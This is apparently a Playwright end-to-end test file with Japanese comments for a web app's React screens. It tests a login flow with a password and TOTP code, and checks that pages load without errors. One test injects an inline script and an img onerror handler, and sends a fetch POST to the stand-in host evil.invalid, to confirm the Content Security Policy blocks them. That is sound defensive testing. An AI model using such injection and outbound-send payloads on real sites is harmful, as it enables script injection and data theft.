// ERB から React・Mantine に移した画面の通しのテスト（DS-05 19 章）: 画面からのログイン（ID・パスワード → 確認コード → 試験の一覧）と、
// DM が開く画面が、スクリプトのエラーと CSP の違反なしに見出しまで出ること（タブの題も見出しになる）
import { createHmac } from "node:crypto"
import { readFileSync } from "node:fs"
import { expect, test, type Page } from "@playwright/test"

type Cookie = { name: string; value: string }
type State = {
  study: string
  dm_cookie: Cookie
  login: { login: string; password: string; secret: string }
  dm_paths: string[]
}

const state = (): State => JSON.parse(readFileSync("tmp/e2e/state.json", "utf8")) as State

// RFC 6238 の TOTP（SHA-1・30 秒・6 桁。認証アプリと同じ）
function totp(secret: string, now = Date.now()): string {
  const alphabet = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567"
  const bits = [...secret.replace(/=+$/, "").toUpperCase()].map((c) => alphabet.indexOf(c).toString(2).padStart(5, "0")).join("")
  const key = Buffer.from((bits.match(/.{8}/g) ?? []).map((b) => parseInt(b, 2)))
  const counter = Buffer.alloc(8)
  counter.writeBigUInt64BE(BigInt(Math.floor(now / 30_000)))
  const mac = createHmac("sha1", key).update(counter).digest()
  const offset = mac[mac.length - 1] & 0xf
  return ((mac.readUInt32BE(offset) & 0x7fffffff) % 1_000_000).toString().padStart(6, "0")
}

// スクリプトのエラーと CSP の違反を集める
function watchErrors(page: Page): string[] {
  const errors: string[] = []
  page.on("pageerror", (e) => errors.push(`pageerror: ${e.message}`))
  page.on("console", (m) => {
    if (m.type() === "error" && /Content Security Policy|Refused to/.test(m.text())) errors.push(`csp: ${m.text()}`)
  })
  return errors
}

// 画像が読み込めたか（404 などで壊れていないか）
async function expectImageLoaded(page: Page, image: ReturnType<Page["getByTestId"]>) {
  await expect.poll(() => image.evaluate((img) => (img as HTMLImageElement).naturalWidth)).toBeGreaterThan(0)
}

// 混入したスクリプトの動きを、CSP が実際に止めること（OI-B34）
test("ログインの後の画面で、inline のスクリプト・外への送信・ほかのサイトの読み込みが止まる", async ({ page, context, baseURL }) => {
  const s = state()
  await context.addCookies([{ ...s.dm_cookie, domain: new URL(baseURL!).hostname, path: "/", secure: true, httpOnly: true, sameSite: "Lax" }])
  await page.goto(s.dm_paths[0])
  const blocked = await page.evaluate(async () => {
    const seen: string[] = []
    document.addEventListener("securitypolicyviolation", (e) => seen.push(e.effectiveDirective))
    const script = document.createElement("script")
    script.textContent = "window.__injected = true"
    document.body.appendChild(script)
    const holder = document.createElement("div")
    holder.innerHTML = '<img src="/no-such.png" onerror="window.__injected = true"><img src="https://evil.invalid/x.png">'
    document.body.appendChild(holder)
    const sent = await fetch("https://evil.invalid/", { method: "POST", body: "x", mode: "no-cors" }).then(() => true, () => false)
    await new Promise((r) => setTimeout(r, 500))
    return { ran: "__injected" in window, sent, seen: [...new Set(seen)].sort() }
  })
  expect(blocked.ran).toBe(false)
  expect(blocked.sent).toBe(false)
  expect(blocked.seen).toEqual(["connect-src", "img-src", "script-src-attr", "script-src-elem"])
})

test("画面からログインする: ID・パスワード → 確認コード → 試験の一覧（URS-USR-001）", async ({ page }) => {
  const s = state()
  const errors = watchErrors(page)
  await page.goto("/login")
  await expect(page.getByTestId("environment")).toBeVisible() // 中央のカードの上の帯（環境の表示）
  await expect(page).toHaveTitle(/^ログイン \| /)
  await expectImageLoaded(page, page.getByTestId("brand-logo")) // ロゴ（public/brand）が届く
  await expectImageLoaded(page, page.getByTestId("brand-mark").locator("img"))
  await page.getByRole("textbox", { name: "ログイン ID" }).fill(s.login.login)
  await page.getByRole("textbox", { name: "パスワード", exact: true }).fill(s.login.password)
  await expect(page.getByRole("button", { name: "パスワードの表示・非表示" })).toBeVisible() // 読み上げの名前も日本語
  await page.getByRole("button", { name: "ログイン", exact: true }).click()

  const code = page.getByRole("textbox", { name: "確認コード" })
  await expect(code).toBeVisible()
  await code.fill(totp(s.login.secret))
  await page.getByRole("button", { name: "確認", exact: true }).click()

  await expect(page.getByRole("heading", { name: "試験の一覧" })).toBeVisible()
  await expect(page.getByTestId("studies").getByRole("link", { name: s.study })).toBeVisible()
  await expect(page).toHaveTitle(/^試験の一覧 \| /)
  await expectImageLoaded(page, page.getByTestId("brand-mark").locator("img"))

  // ログインでトークンが変わっても、読み直さずにそのままログアウトできる（最初のページの <meta> の古いトークンを送らない）。
  // ログアウトはヘッダーの利用者のメニューの中（段階 24-2）。メニューにはログイン ID を出す
  await page.getByTestId("user-menu").click()
  await expect(page.getByRole("menu")).toContainText(`ログイン ID ${s.login.login}`)
  await page.getByRole("menuitem", { name: "ログアウト" }).click()
  await expect(page.getByRole("button", { name: "ログイン", exact: true })).toBeVisible()
  expect(errors).toEqual([])
})

test("DM が開く画面は、エラーなしに見出しまで出る", async ({ page, context, baseURL }) => {
  const s = state()
  const domain = new URL(baseURL!).hostname
  await context.addCookies([{ ...s.dm_cookie, domain, path: "/", secure: true, httpOnly: true, sameSite: "Lax" }])
  const errors = watchErrors(page)
  for (const path of s.dm_paths) {
    const response = await page.goto(path)
    expect(response?.status(), path).toBe(200)
    const heading = page.getByRole("heading", { level: 2 }).first()
    await expect(heading, path).toBeVisible()
    await expect(page, path).toHaveTitle(`${await heading.innerText()} | DaybrAIk`)
  }
  expect(errors).toEqual([])
})
